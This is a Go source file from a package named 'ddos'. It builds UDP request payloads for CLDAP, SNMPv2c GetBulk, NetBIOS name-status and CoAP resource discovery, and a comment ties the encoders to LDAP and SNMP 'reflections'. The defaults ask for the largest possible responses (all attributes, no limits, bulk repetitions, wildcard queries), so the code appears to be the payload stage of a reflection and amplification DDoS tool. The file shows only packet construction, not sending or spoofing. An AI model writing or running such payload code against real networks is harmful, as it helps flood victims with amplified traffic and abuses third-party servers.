package ddos

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"strconv"
	"strings"
)

// ---- Minimal BER/DER encoder used by LDAP and SNMP reflections ----

func berLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var tmp [8]byte
	i := len(tmp)
	for v := n; v > 0; v >>= 8 {
		i--
		tmp[i] = byte(v)
	}
	out := make([]byte, 0, 1+len(tmp)-i)
	out = append(out, byte(0x80|(len(tmp)-i)))
	return append(out, tmp[i:]...)
}

func berTLV(tag byte, content []byte) []byte {
	out := make([]byte, 0, 1+len(berLength(len(content)))+len(content))
	out = append(out, tag)
	out = append(out, berLength(len(content))...)
	return append(out, content...)
}

func berIntegerContent(v int64) []byte {
	if v == 0 {
		return []byte{0}
	}
	var tmp [8]byte
	u := uint64(v)
	i := len(tmp)
	for u > 0 {
		i--
		tmp[i] = byte(u)
		u >>= 8
	}
	if tmp[i]&0x80 != 0 {
		i--
		tmp[i] = 0
	}
	return append([]byte(nil), tmp[i:]...)
}

func berInt(v int64) []byte {
	return berTLV(0x02, berIntegerContent(v))
}

func berEnumerated(v int64) []byte {
	return berTLV(0x0a, berIntegerContent(v))
}

func berOctet(s []byte) []byte {
	return berTLV(0x04, s)
}

func optBool(j *job, section, key string, def bool) bool {
	if m, ok := j.req.Options[section].(map[string]any); ok {
		if v, ok := m[key].(bool); ok {
			return v
		}
	}
	return def
}

// ---- CLDAP (Connectionless LDAP over UDP) ----

func splitLDAPEqualityFilter(text string) (string, string, error) {
	f := strings.TrimSpace(text)
	if strings.HasPrefix(f, "(") || strings.HasSuffix(f, ")") {
		if !(strings.HasPrefix(f, "(") && strings.HasSuffix(f, ")") && len(f) >= 3) {
			return "", "", fmt.Errorf("cldap.filter must use a single equality filter such as (objectClass=*)")
		}
		f = f[1 : len(f)-1]
	}
	if strings.ContainsAny(f, "()<>~") {
		return "", "", fmt.Errorf("cldap.filter only supports one equality match")
	}
	i := strings.IndexByte(f, '=')
	if i <= 0 {
		return "", "", fmt.Errorf("cldap.filter must be an equality filter attr=value")
	}
	attr, val := f[:i], f[i+1:]
	if attr == "" || len(attr) > 127 || len(val) > 255 {
		return "", "", fmt.Errorf("cldap.filter attribute/value out of range")
	}
	return attr, val, nil
}

// buildCLDAPSearchRequest emits an LDAPv3 SearchRequest with messageID 1.
// The default search is subtree search on the root DSE, equality filter
// (objectClass=*), requesting all user attributes ("*").
func buildCLDAPSearchRequest(j *job) ([]byte, error) {
	base := optStr(j, "cldap", "base_dn", "")
	if len(base) > 1024 {
		return nil, fmt.Errorf("cldap.base_dn too long")
	}
	scope := optInt(j, "cldap", "scope", 2)
	if scope < 0 || scope > 2 {
		return nil, fmt.Errorf("cldap.scope must be 0, 1 or 2")
	}
	deref := optInt(j, "cldap", "deref", 0)
	if deref < 0 || deref > 3 {
		return nil, fmt.Errorf("cldap.deref must be 0..3")
	}
	attrName, attrVal, err := splitLDAPEqualityFilter(optStr(j, "cldap", "filter", "(objectClass=*)"))
	if err != nil {
		return nil, err
	}
	attrs := optList(j, "cldap", "attributes")
	if len(attrs) == 0 {
		attrs = []string{"*"}
	}
	if len(attrs) > 32 {
		return nil, fmt.Errorf("cldap.attributes supports at most 32 entries")
	}
	var attrContent []byte
	for _, a := range attrs {
		if a == "" || len(a) > 255 {
			return nil, fmt.Errorf("cldap attribute name empty or too long")
		}
		attrContent = append(attrContent, berOctet([]byte(a))...)
	}
	eq := append(berOctet([]byte(attrName)), berOctet([]byte(attrVal))...)
	filter := berTLV(0xa3, eq)
	var search []byte
	search = append(search, berOctet([]byte(base))...)
	search = append(search, berEnumerated(int64(scope))...)
	search = append(search, berEnumerated(int64(deref))...)
	search = append(search, berInt(0)...) // sizeLimit: no client limit
	search = append(search, berInt(0)...) // timeLimit: no client limit
	search = append(search, berTLV(0x01, []byte{0})...)
	search = append(search, filter...)
	search = append(search, berTLV(0x30, attrContent)...)
	searchOp := berTLV(0x63, search)
	return berTLV(0x30, append(berInt(1), searchOp...)), nil
}

// ---- SNMPv2c GetBulk ----

func encodeOIDContent(text string) ([]byte, error) {
	parts := strings.Split(strings.TrimSpace(text), ".")
	if len(parts) < 2 || len(parts) > 128 {
		return nil, fmt.Errorf("OID must have 2..128 arcs")
	}
	arcs := make([]uint64, len(parts))
	for i, p := range parts {
		if p == "" {
			return nil, fmt.Errorf("invalid OID %q", text)
		}
		v, err := strconv.ParseUint(p, 10, 32)
		if err != nil {
			return nil, fmt.Errorf("invalid OID arc %q", p)
		}
		arcs[i] = v
	}
	if arcs[0] > 2 || (arcs[0] < 2 && arcs[1] > 39) {
		return nil, fmt.Errorf("invalid OID first/second arcs")
	}
	appendBase128 := func(dst []byte, v uint64) []byte {
		var tmp [10]byte
		i := len(tmp) - 1
		tmp[i] = byte(v & 0x7f)
		for v >>= 7; v > 0; v >>= 7 {
			i--
			tmp[i] = byte(v&0x7f) | 0x80
		}
		return append(dst, tmp[i:]...)
	}
	out := appendBase128(nil, arcs[0]*40+arcs[1])
	for _, a := range arcs[2:] {
		out = appendBase128(out, a)
	}
	return out, nil
}

// buildSNMPGetBulk emits an SNMPv2c GetBulkRequest PDU with one Null-valued
// VarBind per configured OID.
func buildSNMPGetBulk(j *job) ([]byte, error) {
	community := optStr(j, "snmp", "community", "public")
	if len(community) > 255 {
		return nil, fmt.Errorf("snmp.community too long")
	}
	maxRep := optInt(j, "snmp", "max_repetitions", 50)
	if maxRep < 1 || maxRep > 1000 {
		return nil, fmt.Errorf("snmp.max_repetitions must be in 1..1000")
	}
	oids := optList(j, "snmp", "oids")
	if len(oids) == 0 {
		oids = []string{"1.3.6.1.2.1"}
	}
	if len(oids) > 32 {
		return nil, fmt.Errorf("snmp.oids supports at most 32 entries")
	}
	var bindings []byte
	for _, oidText := range oids {
		oidContent, err := encodeOIDContent(oidText)
		if err != nil {
			return nil, err
		}
		vb := append(berTLV(0x06, oidContent), 0x05, 0x00) // NULL value
		bindings = append(bindings, berTLV(0x30, vb)...)
	}
	var rb [4]byte
	_, _ = rand.Read(rb[:])
	requestID := int64(binary.BigEndian.Uint32(rb[:]) & 0x7fffffff)
	var pdu []byte
	pdu = append(pdu, berInt(requestID)...)
	pdu = append(pdu, berInt(0)...) // non-repeaters
	pdu = append(pdu, berInt(int64(maxRep))...)
	pdu = append(pdu, berTLV(0x30, bindings)...)
	getBulk := berTLV(0xa5, pdu)
	var msg []byte
	msg = append(msg, berInt(1)...) // SNMPv2c
	msg = append(msg, berOctet([]byte(community))...)
	msg = append(msg, getBulk...)
	return berTLV(0x30, msg), nil
}

// ---- NetBIOS Name Service wildcard query ----

func encodeNetBIOSName(name string, suffix byte) ([]byte, error) {
	if name == "*" {
		raw := make([]byte, 16)
		raw[0] = '*'
		return encodeFirstLevelNetBIOS(raw)
	}
	b := []byte(name)
	if len(b) == 0 || len(b) > 15 {
		return nil, fmt.Errorf("netbios.name must contain 1..15 bytes or be *")
	}
	raw := make([]byte, 16)
	copy(raw, b)
	raw[15] = suffix
	return encodeFirstLevelNetBIOS(raw)
}

func encodeFirstLevelNetBIOS(raw []byte) ([]byte, error) {
	if len(raw) != 16 {
		return nil, fmt.Errorf("NetBIOS name must be 16 bytes")
	}
	out := make([]byte, 34)
	out[0] = 32
	for i, b := range raw {
		out[1+i*2] = 'A' + (b >> 4)
		out[2+i*2] = 'A' + (b & 0x0f)
	}
	out[33] = 0
	return out, nil
}

func buildNetBIOSQuery(j *job) ([]byte, error) {
	name := strings.TrimSpace(optStr(j, "netbios", "name", "*"))
	if name == "" {
		name = "*"
	}
	suffix := optInt(j, "netbios", "suffix", 0)
	if suffix < 0 || suffix > 255 {
		return nil, fmt.Errorf("netbios.suffix must be in 0..255")
	}
	qname, err := encodeNetBIOSName(name, byte(suffix))
	if err != nil {
		return nil, err
	}
	qtype := uint16(0x0021) // NBSTAT
	switch strings.ToUpper(strings.TrimSpace(optStr(j, "netbios", "qtype", "NBSTAT"))) {
	case "NBSTAT", "0X21", "33":
		qtype = 0x0021
	case "NB", "0X20", "32":
		qtype = 0x0020
	default:
		return nil, fmt.Errorf("netbios.qtype must be NBSTAT or NB")
	}
	p := make([]byte, 12)
	_, _ = rand.Read(p[0:2])
	binary.BigEndian.PutUint16(p[2:4], 0x0110) // opcode QUERY, RD + broadcast
	binary.BigEndian.PutUint16(p[4:6], 1)      // QDCOUNT
	p = append(p, qname...)
	var tail [4]byte
	binary.BigEndian.PutUint16(tail[0:2], qtype)
	binary.BigEndian.PutUint16(tail[2:4], 1) // IN
	return append(p, tail[:]...), nil
}

// ---- CoAP GET / URI discovery ----

func coapNibble(v int) (byte, []byte, error) {
	if v < 0 {
		return 0, nil, fmt.Errorf("negative CoAP option field")
	}
	if v < 13 {
		return byte(v), nil, nil
	}
	if v < 269 {
		return 13, []byte{byte(v - 13)}, nil
	}
	if v < 65805 {
		e := v - 269
		return 14, []byte{byte(e >> 8), byte(e)}, nil
	}
	return 0, nil, fmt.Errorf("CoAP option field too large")
}

func appendCoAPOption(dst []byte, delta, length int, value []byte) ([]byte, error) {
	dn, de, err := coapNibble(delta)
	if err != nil {
		return nil, err
	}
	ln, le, err := coapNibble(length)
	if err != nil {
		return nil, err
	}
	dst = append(dst, dn<<4|ln)
	dst = append(dst, de...)
	dst = append(dst, le...)
	return append(dst, value...), nil
}

func buildCoAPPayload(j *job) ([]byte, error) {
	confirmable := optBool(j, "coap", "confirmable", true)
	msgType := byte(0) // CON
	if !confirmable {
		msgType = 1 // NON
	}
	method := strings.ToUpper(strings.TrimSpace(optStr(j, "coap", "method", "GET")))
	code := map[string]byte{"GET": 1, "POST": 2, "PUT": 3, "DELETE": 4}[method]
	if code == 0 {
		return nil, fmt.Errorf("coap.method must be GET, POST, PUT or DELETE")
	}
	uri := optStr(j, "coap", "uri", "/.well-known/core")
	if !strings.HasPrefix(uri, "/") {
		return nil, fmt.Errorf("coap.uri must start with /")
	}
	path, query, _ := strings.Cut(uri, "?")
	var options []byte
	var err error
	prev := 0
	for _, seg := range strings.Split(strings.TrimPrefix(path, "/"), "/") {
		if seg == "" {
			continue
		}
		options, err = appendCoAPOption(options, 11-prev, len([]byte(seg)), []byte(seg))
		if err != nil {
			return nil, err
		}
		prev = 11
	}
	if query != "" {
		for _, q := range strings.Split(query, "&") {
			if q == "" {
				continue
			}
			options, err = appendCoAPOption(options, 15-prev, len([]byte(q)), []byte(q))
			if err != nil {
				return nil, err
			}
			prev = 15
		}
	}
	payload := optStr(j, "coap", "payload", "")
	if len(payload) > 1024 {
		return nil, fmt.Errorf("coap.payload supports at most 1024 bytes")
	}
	p := make([]byte, 4)
	p[0] = 0x40 | msgType<<4 // version 1, token length 0
	p[1] = code
	_, _ = rand.Read(p[2:4])
	p = append(p, options...)
	if payload != "" {
		p = append(p, 0xff)
		p = append(p, []byte(payload)...)
	}
	return p, nil
}
